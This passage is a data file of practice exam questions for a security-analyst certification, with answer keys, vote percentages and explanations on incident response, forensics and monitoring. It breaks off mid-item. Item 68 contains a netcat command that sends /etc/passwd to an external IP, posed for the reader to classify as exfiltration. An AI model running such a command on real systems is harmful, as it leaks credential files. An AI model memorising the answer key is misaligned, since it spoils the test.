    {
        id: 63,
        question: "An analyst discovers that encrypted traffic is leaving the network to a known malicious IP address. Which of the following would be the best way to investigate this traffic?",
        options: [
            "Decrypt the traffic using the organization's private key",
            "Analyze SSL/TLS certificates and connection metadata",
            "Block all encrypted traffic",
            "Ignore it since encrypted traffic cannot be analyzed"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (86%)",
        explanation: "While the payload is encrypted, certificate information, destination IPs, connection patterns, and metadata can provide valuable intelligence."
    },
    {
        id: 64,
        question: "During a forensic investigation, an analyst needs to create an exact bit-by-bit copy of a hard drive. Which of the following tools should be used?",
        options: [
            "xcopy",
            "robocopy",
            "dd",
            "tar"
        ],
        correctAnswer: 2,
        multipleAnswers: false,
        communityVotes: "C (95%)",
        explanation: "The 'dd' command creates forensically sound bit-by-bit copies of storage media, preserving all data including deleted files."
    },
    {
        id: 65,
        question: "A security analyst needs to determine the IP address associated with a suspicious domain. Which of the following commands should be used?",
        options: [
            "ping",
            "nslookup",
            "netstat",
            "tracert"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (93%)",
        explanation: "nslookup queries DNS to resolve domain names to IP addresses and vice versa."
    },
    {
        id: 66,
        question: "Which of the following best describes indicator of compromise (IOC)?",
        options: [
            "A preventive control that stops attacks",
            "Evidence that a security incident has occurred",
            "A vulnerability that could be exploited",
            "A security policy requirement"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (97%)",
        explanation: "An Indicator of Compromise (IOC) is forensic evidence that suggests a system has been breached or infected."
    },
    {
        id: 67,
        question: "An organization has deployed EDR solutions on all endpoints. Which of the following capabilities would this provide?",
        options: [
            "Real-time monitoring and response to endpoint threats",
            "Network traffic encryption",
            "Patch management automation",
            "Email filtering"
        ],
        correctAnswer: 0,
        multipleAnswers: false,
        communityVotes: "A (98%)",
        explanation: "Endpoint Detection and Response (EDR) provides continuous monitoring, detection, and response capabilities for endpoint threats."
    },
    {
        id: 68,
        question: "A security analyst observes the following log entry:\n\n2024-01-15 10:23:45 user=admin src=192.168.1.50 dst=10.0.0.5 'cat /etc/passwd | nc 203.0.113.10 4444'\n\nWhich of the following best describes this activity?",
        options: [
            "Privilege escalation",
            "Data exfiltration",
            "Lateral movement",
            "Reconnaissance"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (91%)",
        explanation: "The command pipes the password file to netcat (nc) sending it to an external IP, which is data exfiltration."
    },
    {
        id: 69,
        question: "Which of the following frameworks is specifically designed for threat intelligence sharing?",
        options: [
            "NIST CSF",
            "STIX/TAXII",
            "COBIT",
            "ISO 27001"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (94%)",
        explanation: "STIX (Structured Threat Information Expression) and TAXII (Trusted Automated Exchange of Intelligence Information) are designed for sharing threat intelligence."
    },
    {
        id: 70,
        question: "An analyst is reviewing firewall rules and notices that a rule allows all traffic from 0.0.0.0/0 to the internal network. Which of the following best describes this configuration?",
        options: [
            "Proper configuration for internet-facing services",
            "Security misconfiguration that should be remediated",
            "Standard default rule",
            "Required for outbound traffic"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (96%)",
        explanation: "Allowing all traffic from anywhere (0.0.0.0/0) to internal networks is a critical security misconfiguration."
    },
    {
        id: 71,
        question: "During incident response, an analyst has isolated an infected workstation from the network. Which phase of the incident response lifecycle is this?",
        options: [
            "Preparation",
            "Detection and Analysis",
            "Containment",
            "Eradication"
        ],
        correctAnswer: 2,
        multipleAnswers: false,
        communityVotes: "C (98%)",
        explanation: "Isolating systems to prevent spread is part of the Containment phase of incident response."
    },
    {
        id: 72,
        question: "A security analyst needs to verify the integrity of a downloaded file. Which of the following should be used?",
        options: [
            "Digital signature",
            "Encryption",
            "Hash value comparison",
            "SSL certificate"
        ],
        correctAnswer: 2,
        multipleAnswers: false,
        communityVotes: "C (89%)",
        explanation: "Comparing the hash value of the downloaded file with the published hash verifies the file hasn't been modified."
    },
    {
        id: 73,
        question: "Which of the following attack types attempts to exhaust system resources to make a service unavailable?",
        options: [
            "Man-in-the-middle",
            "Denial of service",
            "SQL injection",
            "Cross-site scripting"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (100%)",
        explanation: "Denial of Service (DoS) attacks aim to exhaust resources like bandwidth, CPU, or memory to make services unavailable."
    },
    {
        id: 74,
        question: "An organization wants to test its detection and response capabilities without causing actual damage. Which of the following exercises would be most appropriate?",
        options: [
            "Red team exercise",
            "Tabletop exercise",
            "Purple team exercise",
            "Disaster recovery test"
        ],
        correctAnswer: 2,
        multipleAnswers: false,
        communityVotes: "C (76%) B (24%)",
        explanation: "Purple team exercises combine red team (attack) and blue team (defense) to test and improve detection and response in a collaborative, controlled manner."
    },
    {
        id: 75,
        question: "Which of the following log sources would be most valuable for investigating a potential insider threat involving unauthorized file access?",
        options: [
            "Firewall logs",
            "File access logs",
            "DNS logs",
            "DHCP logs"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (95%)",
        explanation: "File access logs track who accessed what files and when, making them essential for investigating unauthorized file access."
    },
    {
        id: 76,
        question: "A security analyst is tasked with reducing false positives in the SIEM. Which of the following would be the best approach?",
        options: [
            "Disable all alerts",
            "Tune correlation rules and add context",
            "Increase alert severity levels",
            "Reduce log collection"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (92%)",
        explanation: "Tuning correlation rules and adding contextual information helps reduce false positives while maintaining detection capabilities."
    },
    {
        id: 77,
        question: "Which of the following best describes the purpose of a honeypot?",
        options: [
            "Encrypt sensitive data",
            "Attract and detect attackers",
            "Backup critical systems",
            "Filter malicious emails"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (99%)",
        explanation: "Honeypots are decoy systems designed to attract attackers and gather intelligence about attack methods."
    },
    {
        id: 78,
        question: "An analyst discovers that malware on a system is using a technique to hide its presence by modifying system utilities. Which of the following best describes this technique?",
        options: [
            "Rootkit",
            "Trojan",
            "Worm",
            "Ransomware"
        ],
        correctAnswer: 0,
        multipleAnswers: false,
        communityVotes: "A (97%)",
        explanation: "Rootkits hide malware by modifying operating system components and utilities to conceal malicious processes and files."
    },
    {
        id: 79,
        question: "During a vulnerability assessment, an analyst discovers that SSL 2.0 is enabled on a web server. Which of the following actions should be taken?",
        options: [
            "No action needed as SSL provides encryption",
            "Disable SSL 2.0 and enable TLS 1.2 or higher",
            "Configure SSL 2.0 with stronger ciphers",
            "Add SSL 3.0 as an alternative"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (98%)",
        explanation: "SSL 2.0 has known vulnerabilities and should be disabled in favor of TLS 1.2 or higher."
    },
    {
        id: 80,
        question: "A company wants to ensure that employees cannot access social media sites during work hours. Which of the following would be most effective?",
        options: [
            "Web content filtering",
            "Email filtering",
            "Data loss prevention",
            "Intrusion prevention system"
        ],
        correctAnswer: 0,
        multipleAnswers: false,
        communityVotes: "A (94%)",
        explanation: "Web content filtering can block access to specific categories of websites, including social media sites."
    },
    {
        id: 81,
        question: "An analyst is investigating an incident where an attacker successfully bypassed authentication using a vulnerability in a legacy system. Which of the following should be recommended to prevent similar incidents in the future?",
        options: [
            "Implement multi-factor authentication",
            "Apply security patches and updates",
            "Install antivirus software",
            "Enable full disk encryption"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (85%)",
        explanation: "Security patches and updates address known vulnerabilities in legacy systems that could be exploited to bypass authentication."
    },
    {
        id: 82,
        question: "Which of the following best describes the difference between a false positive and a false negative in security monitoring?",
        options: [
            "False positive: alert triggered when no threat exists; false negative: no alert when threat exists",
            "False positive: no alert when threat exists; false negative: alert triggered when no threat exists",
            "They are the same thing",
            "False positives are more dangerous than false negatives"
        ],
        correctAnswer: 0,
        multipleAnswers: false,
        communityVotes: "A (99%)",
        explanation: "A false positive is an incorrect alert (crying wolf), while a false negative is a missed detection (threat goes undetected)."
    },
    {
        id: 83,
        question: "A security analyst receives an alert about a possible lateral movement within the network. Which of the following indicators would most strongly suggest lateral movement?",
        options: [
            "Outbound traffic to known malicious IPs",
            "Failed login attempts from external sources",
            "Internal host making connections to multiple other internal hosts using administrative protocols",
            "High volume of DNS queries"
        ],
        correctAnswer: 2,
        multipleAnswers: false,
        communityVotes: "C (93%)",
        explanation: "Lateral movement involves an attacker moving between systems internally, often using admin protocols like RDP, SMB, or WMI."
    },
    {
        id: 84,
        question: "An organization is implementing a vulnerability management program. Which of the following should be the first step?",
        options: [
            "Patch all systems",
            "Conduct a vulnerability scan",
            "Create an asset inventory",
            "Implement a WAF"
        ],
        correctAnswer: 2,
        multipleAnswers: false,
        communityVotes: "C (88%)",
        explanation: "Creating an asset inventory is the foundation of vulnerability management - you can't protect what you don't know exists."
    },
    {
        id: 85,
        question: "During a forensic investigation, an analyst must ensure that evidence is admissible in court. Which of the following is most critical?",
        options: [
            "Using the latest forensic tools",
            "Maintaining proper chain of custody",
            "Completing the investigation quickly",
            "Sharing findings on social media"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (100%)",
        explanation: "Chain of custody documentation is critical for evidence admissibility, proving evidence hasn't been tampered with."
    },
    {
        id: 86,
        question: "A security analyst is reviewing packet captures and sees repeated SYN packets to various ports on a target system without any corresponding ACK packets. Which of the following is most likely occurring?",
        options: [
            "SYN flood attack",
            "Port scan",
            "ARP spoofing",
            "DNS poisoning"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (87%)",
        explanation: "Repeated SYN packets to various ports without completing the handshake (no ACK) is characteristic of a TCP SYN scan."
    },
    {
        id: 87,
        question: "An organization wants to ensure that all employees receive security awareness training. Which of the following metrics would best measure the effectiveness of this training?",
        options: [
            "Number of employees who completed the training",
            "Reduction in successful phishing attempts",
            "Length of training sessions",
            "Cost of training program"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (91%)",
        explanation: "The effectiveness of security awareness training is best measured by behavioral changes, such as reduction in successful phishing attempts."
    },
    {
        id: 88,
        question: "Which of the following scanning techniques is most likely to evade IDS/IPS detection?",
        options: [
            "Full connect scan",
            "Slow scan with randomized timing",
            "UDP scan",
            "Aggressive scan with all options enabled"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (84%)",
        explanation: "Slow scans with randomized timing spread out the activity over time, making it harder for IDS/IPS to detect the pattern."
    },
    {
        id: 89,
        question: "An analyst discovers that a compromised system is beaconing to an external IP address every 60 seconds. Which phase of the Cyber Kill Chain does this represent?",
        options: [
            "Reconnaissance",
            "Delivery",
            "Command and Control",
            "Actions on Objectives"
        ],
        correctAnswer: 2,
        multipleAnswers: false,
        communityVotes: "C (96%)",
        explanation: "Regular beaconing to external IPs is characteristic of Command and Control (C2) communications."
    },
    {
        id: 90,
        question: "A company's web application is vulnerable to session fixation attacks. Which of the following is the best mitigation?",
        options: [
            "Implement HTTPS",
            "Regenerate session IDs after successful authentication",
            "Use strong passwords",
            "Enable logging"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (90%)",
        explanation: "Session fixation is mitigated by regenerating session IDs after authentication, preventing attackers from using pre-set session IDs."
    },
    {
        id: 91,
        question: "Which of the following is the primary benefit of implementing security orchestration?",
        options: [
            "Reduces the need for security staff",
            "Automates repetitive tasks and improves response time",
            "Eliminates all security threats",
            "Replaces the need for a SIEM"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (95%)",
        explanation: "Security orchestration automates repetitive security tasks, allowing faster response times and freeing analysts for complex investigations."
    },
    {
        id: 92,
        question: "An analyst is reviewing logs and sees the following entry:\n\nPOST /login.php HTTP/1.1\nContent-Length: 1048576\n\nWhich of the following attacks is most likely being attempted?",
        options: [
            "SQL injection",
            "Buffer overflow",
            "Cross-site scripting",
            "Directory traversal"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (82%)",
        explanation: "An unusually large content length (1MB+) in a POST request to a login page suggests a buffer overflow attempt."
    },
    {
        id: 93,
        question: "A security team wants to identify assets that could be affected by a newly disclosed vulnerability. Which of the following processes would be most effective?",
        options: [
            "Penetration testing",
            "Asset management and inventory correlation",
            "Security awareness training",
            "Firewall rule review"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (89%)",
        explanation: "Asset management and inventory systems can quickly correlate which systems have the vulnerable software or configuration."
    },
    {
        id: 94,
        question: "Which of the following best describes the concept of 'defense in depth'?",
        options: [
            "Using only the strongest security control",
            "Implementing multiple layers of security controls",
            "Focusing security on the network perimeter",
            "Encrypting all data"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (100%)",
        explanation: "Defense in depth involves implementing multiple layers of security controls so that if one fails, others still provide protection."
    },
    {
        id: 95,
        question: "An analyst is investigating a security incident and needs to determine which processes were running on a Windows system at a specific time. Which of the following artifacts would be most useful?",
        options: [
            "Prefetch files",
            "Registry hives",
            "Event logs",
            "Browser history"
        ],
        correctAnswer: 0,
        multipleAnswers: false,
        communityVotes: "A (78%) C (22%)",
        explanation: "Prefetch files contain information about program execution including timestamps and run counts, making them valuable for timeline analysis."
    },
    {
        id: 96,
        question: "A company wants to prevent employees from copying sensitive data to USB drives. Which of the following would be most effective?",
        options: [
            "Firewall rules",
            "Data Loss Prevention (DLP)",
            "Antivirus software",
            "VPN"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (96%)",
        explanation: "DLP solutions can monitor and prevent sensitive data from being copied to removable media like USB drives."
    },
    {
        id: 97,
        question: "Which of the following threat intelligence sources would provide the most timely information about emerging threats?",
        options: [
            "Annual threat reports",
            "Real-time threat feeds",
            "Security textbooks",
            "Monthly newsletters"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (100%)",
        explanation: "Real-time threat feeds provide immediate, up-to-date information about emerging threats as they are discovered."
    },
    {
        id: 98,
        question: "An analyst discovers that attackers are using encoded PowerShell commands to evade detection. Which of the following would be most helpful in detecting such attacks?",
        options: [
            "Firewall logs",
            "PowerShell script block logging",
            "DHCP logs",
            "Physical access logs"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (93%)",
        explanation: "PowerShell script block logging records the actual commands executed, including decoded versions of encoded commands."
    },
    {
        id: 99,
        question: "A security analyst needs to determine if a suspicious file has been seen before in the organization. Which of the following would be most useful?",
        options: [
            "File hash database",
            "Antivirus signature",
            "Firewall rules",
            "User account database"
        ],
        correctAnswer: 0,
        multipleAnswers: false,
        communityVotes: "A (88%)",
        explanation: "A file hash database can quickly identify if a file with the same hash has been seen before in the organization."
    },
    {
        id: 100,
        question: "Which of the following is the primary purpose of implementing egress filtering on a network firewall?",
        options: [
            "Block incoming attacks",
            "Prevent data exfiltration and malware communication",
            "Improve network performance",
            "Reduce firewall costs"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (91%)",
        explanation: "Egress filtering controls outbound traffic, helping prevent data exfiltration and blocking malware from communicating with command and control servers."
    },
    {
        id: 101,
        question: "An organization wants to test its incident response procedures without impacting production systems. Which of the following would be most appropriate?",
        options: [
            "Production penetration test",
            "Tabletop exercise",
            "Live-fire drill in production",
            "Disabling all security controls"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (95%)",
        explanation: "Tabletop exercises allow teams to practice incident response procedures through discussion-based scenarios without affecting production."
    },
    {
        id: 102,
        question: "A security analyst observes that a user's account is accessing files that are unrelated to their job function. Which of the following principles is being violated?",
        options: [
            "Least privilege",
            "Separation of duties",
            "Defense in depth",
            "Security through obscurity"
        ],
        correctAnswer: 0,
        multipleAnswers: false,
        communityVotes: "A (86%)",
        explanation: "The principle of least privilege states that users should only have access to resources necessary for their job functions."
    },
    {
        id: 103,
        question: "Which of the following best describes a watering hole attack?",
        options: [
            "Compromising a website frequently visited by the target",
            "Flooding a network with traffic",
            "Phishing via email",
            "Brute forcing passwords"
        ],
        correctAnswer: 0,
        multipleAnswers: false,
        communityVotes: "A (97%)",
        explanation: "A watering hole attack involves compromising a website that the target organization or individuals frequently visit."
    },
    {
        id: 104,
        question: "An analyst needs to quickly identify all systems on the network running a specific vulnerable version of software. Which of the following would be most efficient?",
        options: [
            "Manual inspection of each system",
            "Configuration management database (CMDB) query",
            "Phishing test",
            "Social engineering"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (90%)",
        explanation: "A CMDB or asset inventory system can quickly query and identify systems running specific software versions."
    },
    {
        id: 105,
        question: "During a security assessment, an analyst finds that a web application accepts user input without validation. Which of the following vulnerabilities is most likely present?",
        options: [
            "Injection attacks",
            "Denial of service",
            "Man-in-the-middle",
            "Physical security breach"
        ],
        correctAnswer: 0,
        multipleAnswers: false,
        communityVotes: "A (94%)",
        explanation: "Lack of input validation is the primary cause of injection vulnerabilities like SQL injection, command injection, and XSS."
    },
    {
        id: 106,
        question: "A company implements a new security control that monitors for anomalous user behavior. Which of the following technologies is most likely being used?",
        options: [
            "Firewall",
            "User and Entity Behavior Analytics (UEBA)",
            "Antivirus",
            "VPN"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (96%)",
        explanation: "UEBA specifically monitors user and entity behavior to detect anomalies that could indicate compromised accounts or insider threats."
    },
    {
        id: 107,
        question: "An analyst is creating a report for management about a recent security incident. Which of the following should be included? (Choose two.)",
        options: [
            "Timeline of events",
            "Technical jargon and packet captures",
            "Business impact",
            "Personal opinions about employees"
        ],
        correctAnswer: [0, 2],
        multipleAnswers: true,
        communityVotes: "A, C (92%)",
        explanation: "Management reports should include the timeline of events and business impact, avoiding excessive technical jargon and personal opinions."
    },
    {
        id: 108,
        question: "Which of the following cryptographic attacks attempts to find two inputs that produce the same hash output?",
        options: [
            "Brute force",
            "Collision attack",
            "Rainbow table",
            "Dictionary attack"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (98%)",
        explanation: "A collision attack attempts to find two different inputs that produce the same hash output, compromising hash function integrity."
    },
    {
        id: 109,
        question: "A security analyst needs to ensure that deleted files cannot be recovered from a hard drive before disposal. Which of the following methods is most effective?",
        options: [
            "Empty the recycle bin",
            "Format the drive",
            "Use data wiping software or physical destruction",
            "Delete the partition table"
        ],
        correctAnswer: 2,
        multipleAnswers: false,
        communityVotes: "C (99%)",
        explanation: "Data wiping software (multiple pass overwrite) or physical destruction are the only reliable methods to prevent data recovery."
    },
    {
        id: 110,
        question: "An organization wants to limit the damage from a potential ransomware attack. Which of the following would be most effective?",
        options: [
            "Pay the ransom immediately",
            "Implement regular, tested backups stored offline",
            "Install antivirus only",
            "Disable all user accounts"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (100%)",
        explanation: "Regular, tested backups stored offline ensure data can be restored without paying ransom and limit ransomware impact."
    },
    {
        id: 111,
        question: "Which of the following protocols is most commonly exploited for amplification in DDoS attacks?",
        options: [
            "HTTPS",
            "DNS",
            "SSH",
            "SFTP"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (92%)",
        explanation: "DNS amplification attacks exploit DNS servers to reflect and amplify traffic toward victims, making it a common DDoS vector."
    },
    {
        id: 112,
        question: "An analyst is investigating a potential APT (Advanced Persistent Threat). Which of the following characteristics would most strongly indicate APT activity?",
        options: [
            "Single, opportunistic attack",
            "Low skill level and noisy activity",
            "Targeted, stealthy, and long-term presence",
            "Automated scanning from multiple IPs"
        ],
        correctAnswer: 2,
        multipleAnswers: false,
        communityVotes: "C (97%)",
        explanation: "APTs are characterized by targeted attacks, stealthy techniques, and maintaining long-term persistent access to networks."
    },
    {
        id: 113,
        question: "A security analyst needs to identify the attack surface of a web application. Which of the following activities would be most appropriate?",
        options: [
            "Backup all data",
            "Map all entry points and user inputs",
            "Install antivirus",
            "Implement encryption"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (94%)",
        explanation: "Identifying the attack surface involves mapping all entry points, user inputs, and interfaces where attackers could interact with the application."
    },
    {
        id: 114,
        question: "An organization has implemented network access control (NAC). Which of the following best describes a primary function of NAC?",
        options: [
            "Encrypt all network traffic",
            "Verify device compliance before granting network access",
            "Block all external connections",
            "Scan emails for malware"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (95%)",
        explanation: "NAC verifies that devices meet security requirements (patches, antivirus, etc.) before allowing them to access the network."
    },
    {
        id: 115,
        question: "During an incident investigation, an analyst discovers that attackers used stolen credentials to access systems. Which of the following would have most likely prevented this?",
        options: [
            "Multi-factor authentication",
            "Longer passwords",
            "More complex firewall rules",
            "Additional physical locks"
        ],
        correctAnswer: 0,
        multipleAnswers: false,
        communityVotes: "A (98%)",
        explanation: "Multi-factor authentication requires additional verification beyond passwords, preventing access even with stolen credentials."
    },
    {
        id: 116,
        question: "A company wants to ensure that its security controls are operating effectively. Which of the following activities would best accomplish this goal?",
        options: [
            "Annual security policy review",
            "Continuous monitoring and testing",
            "One-time penetration test",
            "Reading security blogs"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (91%)",
        explanation: "Continuous monitoring and regular testing ensure security controls are consistently operating effectively, not just at a point in time."
    },
    {
        id: 117,
        question: "An analyst receives an alert about unusual outbound traffic on port 53. Which of the following is most likely occurring?",
        options: [
            "Normal web browsing",
            "DNS tunneling or exfiltration",
            "Email communication",
            "File sharing"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (93%)",
        explanation: "Port 53 is used for DNS, and unusual traffic patterns on this port often indicate DNS tunneling for data exfiltration or C2 communication."
    },
    {
        id: 118,
        question: "Which of the following best describes the purpose of security information sharing organizations like ISACs?",
        options: [
            "Sell security products",
            "Share threat intelligence among industry members",
            "Provide free antivirus software",
            "Regulate security standards"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (96%)",
        explanation: "Information Sharing and Analysis Centers (ISACs) facilitate threat intelligence sharing among organizations in specific industries."
    },
    {
        id: 119,
        question: "An analyst is reviewing a security control that prevents users from downloading executable files from the internet. Which type of control is this?",
        options: [
            "Detective",
            "Preventive",
            "Corrective",
            "Compensating"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (89%)",
        explanation: "Preventive controls stop unwanted actions before they occur, such as blocking executable downloads."
    },
    {
        id: 120,
        question: "A security analyst discovers that an application is logging sensitive data in plain text. Which of the following should be recommended?",
        options: [
            "Delete all logs",
            "Implement log encryption or redaction of sensitive data",
            "Disable logging completely",
            "Share logs publicly"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (97%)",
        explanation: "Sensitive data in logs should be encrypted or redacted to prevent exposure while maintaining log usefulness."
    },
    {
        id: 121,
        question: "Which of the following is a key benefit of implementing automated patch management?",
        options: [
            "Eliminates all vulnerabilities",
            "Reduces the window of exposure to known vulnerabilities",
            "Prevents zero-day attacks",
            "Replaces the need for security monitoring"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (94%)",
        explanation: "Automated patch management reduces the time between patch release and deployment, minimizing the exposure window for known vulnerabilities."
    },
    {
        id: 122,
        question: "An analyst is investigating unusual network activity and discovers encrypted traffic to an IP address in a country where the organization has no business operations. Which of the following is the best next step?",
        options: [
            "Ignore it since the traffic is encrypted",
            "Immediately block all traffic to that country",
            "Investigate further using threat intelligence and endpoint analysis",
            "Disable encryption on all systems"
        ],
        correctAnswer: 2,
        multipleAnswers: false,
        communityVotes: "C (91%)",
        explanation: "Unusual encrypted traffic to unexpected locations warrants investigation using threat intelligence and endpoint forensics to determine if it's malicious."
    },
    {
        id: 123,
        question: "A company wants to ensure business continuity in the event of a ransomware attack. Which of the following should be prioritized?",
        options: [
            "Cyber insurance only",
            "Regular, tested backups with offline storage",
            "Antivirus software",
            "Strong passwords"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (99%)",
        explanation: "Regular, tested backups stored offline ensure the organization can recover data without paying ransom, ensuring business continuity."
    },
    {
        id: 124,
        question: "During a security audit, an analyst finds that database backups contain production customer data and are not encrypted. Which of the following risks does this present?",
        options: [
            "Compliance violations and data exposure",
            "Improved performance",
            "Better disaster recovery",
            "No risk"
        ],
        correctAnswer: 0,
        multipleAnswers: false,
        communityVotes: "A (100%)",
        explanation: "Unencrypted backups containing sensitive customer data present significant compliance and data exposure risks."
    },
    {
        id: 125,
        question: "An organization implements a security control that monitors for deviations from baseline configurations. Which type of control is this?",
        options: [
            "Preventive",
            "Detective",
            "Corrective",
            "Compensating"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (87%)",
        explanation: "Monitoring for deviations from baselines is a detective control that identifies when changes or anomalies occur."
    },
    {
        id: 126,
        question: "A security analyst receives an alert about a user account attempting to access a file server at 3:00 AM from an unusual location. Which of the following should be done first?",
        options: [
            "Disable the user account immediately",
            "Investigate the alert to determine if it's legitimate",
            "Ignore it as a false positive",
            "Delete all user files"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (92%)",
        explanation: "The first step is to investigate whether the activity is legitimate (e.g., authorized remote work) before taking action."
    },
    {
        id: 127,
        question: "Which of the following best describes the purpose of a penetration test?",
        options: [
            "Replace security monitoring",
            "Simulate real-world attacks to identify exploitable vulnerabilities",
            "Guarantee complete security",
            "Eliminate all security controls"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (98%)",
        explanation: "Penetration testing simulates real-world attacks to identify vulnerabilities that could actually be exploited by attackers."
    },
    {
        id: 128,
        question: "An analyst discovers that an attacker is using a legitimate system administration tool for malicious purposes. Which of the following best describes this technique?",
        options: [
            "Zero-day exploit",
            "Living off the land (LOLBins)",
            "Phishing",
            "SQL injection"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (93%)",
        explanation: "Living off the land refers to attackers using legitimate system tools (LOLBins) to avoid detection."
    },
    {
        id: 129,
        question: "A company wants to ensure that employees can only access company resources from managed devices. Which of the following should be implemented?",
        options: [
            "Network Access Control (NAC)",
            "Email filtering",
            "Web content filtering",
            "Antivirus software"
        ],
        correctAnswer: 0,
        multipleAnswers: false,
        communityVotes: "A (96%)",
        explanation: "NAC verifies device compliance and management status before granting access to network resources."
    },
    {
        id: 130,
        question: "An analyst is reviewing firewall logs and sees a large number of connection attempts to port 3389. Which of the following is most likely being targeted?",
        options: [
            "Web server (HTTP)",
            "Remote Desktop Protocol (RDP)",
            "DNS server",
            "Email server (SMTP)"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (100%)",
        explanation: "Port 3389 is the default port for Remote Desktop Protocol (RDP), commonly targeted by attackers."
    },
    {
        id: 131,
        question: "Which of the following metrics would best indicate the effectiveness of a vulnerability management program?",
        options: [
            "Number of vulnerabilities found",
            "Time to remediate critical vulnerabilities",
            "Number of scans performed",
            "Cost of scanning tools"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (89%)",
        explanation: "Time to remediation measures how quickly the organization addresses vulnerabilities, indicating program effectiveness."
    },
    {
        id: 132,
        question: "A security analyst discovers evidence of unauthorized privilege escalation on a Linux system. Which of the following files should be examined to investigate this further?",
        options: [
            "/etc/shadow and /var/log/auth.log",
            "/etc/hosts",
            "/etc/fstab",
            "/etc/resolv.conf"
        ],
        correctAnswer: 0,
        multipleAnswers: false,
        communityVotes: "A (95%)",
        explanation: "/etc/shadow contains password hashes and /var/log/auth.log contains authentication and authorization events, both crucial for investigating privilege escalation."
    },
    {
        id: 133,
        question: "An organization wants to ensure that security incidents are handled consistently. Which of the following should be developed?",
        options: [
            "Marketing plan",
            "Incident response plan and playbooks",
            "Sales strategy",
            "Employee handbook"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (100%)",
        explanation: "Incident response plans and playbooks ensure consistent, effective handling of security incidents."
    },
    {
        id: 134,
        question: "A security analyst observes repeated failed SSH login attempts from multiple IP addresses targeting the same server. Which of the following is most likely occurring?",
        options: [
            "Distributed brute force attack",
            "DDoS attack",
            "SQL injection",
            "Cross-site scripting"
        ],
        correctAnswer: 0,
        multipleAnswers: false,
        communityVotes: "A (94%)",
        explanation: "Multiple IPs attempting SSH logins indicates a distributed brute force attack, often using botnets."
    },
    {
        id: 135,
        question: "Which of the following is the primary purpose of implementing separation of duties?",
        options: [
            "Improve employee productivity",
            "Prevent fraud and errors through dual control",
            "Reduce training costs",
            "Eliminate the need for monitoring"
        ],
        correctAnswer: 1,
        multipleAnswers: false,
        communityVotes: "B (97%)",
        explanation: "Separation of duties prevents fraud and errors by requiring multiple people to complete sensitive tasks."
    },
    {
        id: 136,
        question: "An analyst discovers that malware has created a scheduled task to maintain persistence. Where should the analyst look to investigate this on a Windows system?",
        options: [
            "Task Scheduler and Registry Run keys",
            "Web browser history",
            "Desktop shortcuts",
            "Email inbox"
        ],
        correctAnswer: 0,
        multipleAnswers: false,
        communityVotes: "A (98%)",
        explanation: "Scheduled tasks and Registry Run keys are common persistence mechanisms on Windows systems."
    },
    {
        id: 137,
        question: "A company implements a solution that aggregates and correlates security events from multiple sources. Which of the following is being described?",
        options: [
            "Firewall",
            "Antivirus",
            "Security Information and Event Management (SIEM)",
            "VPN"
        ],
        correctAnswer: 2,
        multipleAnswers: false,
        communityVotes: "C (100%)",
        explanation: "SIEM systems aggregate, correlate, and analyze security events from multiple sources to detect threats."
    },
    {
        id: 138,
        question: "During incident response, an analyst needs to preserve volatile data from a running system. Which of the following data types is most volatile and should be collected first?",
        options: [
            "Hard drive contents",
            "RAM contents and running processes",
            "Backup tapes",
            "Printed documents"
        ],
        correctAnswer: 1,
